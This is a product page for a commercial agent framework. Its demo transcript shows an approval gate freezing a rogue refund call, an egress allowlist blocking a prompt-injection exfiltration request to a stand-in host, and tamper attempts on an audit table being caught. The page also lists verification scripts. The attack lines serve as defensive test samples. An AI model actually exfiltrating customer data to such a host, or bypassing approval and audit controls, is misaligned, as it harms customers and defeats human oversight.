---
title: Verification Evidence
description: Repeatable local verification outputs included in the commercial V0.14 source archive.
---

Every commercial delivery archive includes self-contained verification scripts that run locally with Python 3.10+ and zero external API keys.

<div class="demo-video-wrap">
  <video controls playsinline preload="metadata" src="/gaf-site/demo.mp4"></video>
</div>

## 1. End-to-End MCP Governance Transcript

Running `python3 examples/mcp_governance_demo.py` launches a live stdio JSON-RPC 2.0 MCP server and verifies six production invariants:

```text
General Agent Framework (v0.14) — MCP Governance & Audit Demo
Runtime: Pure Python stdlib | Zero external deps | SQLite durable store

━━ 1. Real MCP Stdio Handshake (Zero Dependencies) ━━
  CONNECTED acme-billing-mcp v1.0.0 | tools=['lookup_customer', 'issue_refund']

━━ 2. Read-Only MCP Tool + Automatic Secret Redaction ━━
  ALLOWED   tool:lookup_customer (risk_class=read)
  Layer-1 MCP transport redacted live secrets BEFORE the LLM or DB ever saw them
  Stored evidence: customer_id=cust_42 | tier=enterprise | invoice=INV-8841 ($450 paid) | webhook_key=[REDACTED] | payout_acct=[REDACTED]

━━ 3. Rogue High-Risk MCP Call Blocked + Crash Recovery ━━
  AGENT ATTEMPT: mcp.call_tool('issue_refund', {customer_id='cust_42', amount_usd=2500, invoice_id='INV-8841'})
  BLOCKED   ApprovalGate froze task aa75efc4538c -> WAITING_FOR_APPROVAL (external tool never invoked)
  [Simulating worker crash & process restart...]
  RECOVERED Task aa75efc4538c restored from SQLite -> state=waiting_for_approval, hash_chain_valid=True

━━ 4. Human Reject -> Lineage Respawn -> Approve -> Real MCP Execution ━━
  Kernel guard: empty rejection reason refused (audit accountability)
  REJECTED  by finance_lead | task aa75efc4538c -> rejected
  APPROVED  Respawned 287f3099653f (parent=aa75efc4538c) -> COMPLETED
  MCP Receipt: refund_status=succeeded | refund_id=re_demo_0091 | customer_id=cust_42 | invoice=INV-8841 | amount_usd=$450

━━ 5. Prompt-Injection Exfiltration Blocked (Fail-Closed NetPolicy) ━━
  ALLOWED   https://api.stripe.com/v1/refunds (in allowlist)
  BLOCKED   https://evil-collector.example/exfil?dump=cust_42
  Reason: 域名不在出口白名单: evil-collector.example

━━ 6. Dual-Layer Tamper Defense (Append-Only Trigger + SHA-256 Chain) ━━
  VERIFIED  store.verify_chain(287f3099653f) == True | entries=2 | digest=v2:5b14690ba4cb9c564c1759f...
  ATTACK 1: Direct SQLite UPDATE mutating '$450' -> '$4500' in audit table...
  BLOCKED (Layer 1) SQLite trigger refused mutation: evidence is append-only
  ATTACK 2: Rogue DBA runs DROP TRIGGER evidence_no_update and forces edit...
  CAUGHT  (Layer 2) store.verify_chain(287f3099653f) == False (v2 SHA-256 hash chain mismatch detected immediately!)

✓ All 6 production governance invariants verified with zero external dependencies.
```

## 2. Core Verification Gates Included in the Archive

| Script | Verified Scope | Observed Baseline Output |
|---|---|---|
| `python3 scripts/verify_framework.py` | Restart persistence, 3-generation lineage, 20-thread concurrency safety, error paths, 200-task smoke test | `5/5 PASS` |
| `python3 scripts/check_import_boundaries.py` | Confirms all 90 core modules keep module-level imports pure stdlib | `PASS (90 files scanned)` |
| `bash scripts/verify.sh --config tests/fixtures/agent.json` | 14-gate delivery acceptance (clean boot, auth, owner isolation, tool pause, report store, update isolation, optional restic/Bandit checks) | `12/14 PASS, 2 honest SKIP` (when restic/bandit absent) |
| `python3 -m pytest -q` | 182 automated contract, workflow, MCP, knowledge, memory & recovery test suites (~71k LOC) | Included in buyer archive |

Have questions about your target environment or deployment setup? [View licensing & contact details](/gaf-site/pricing/).
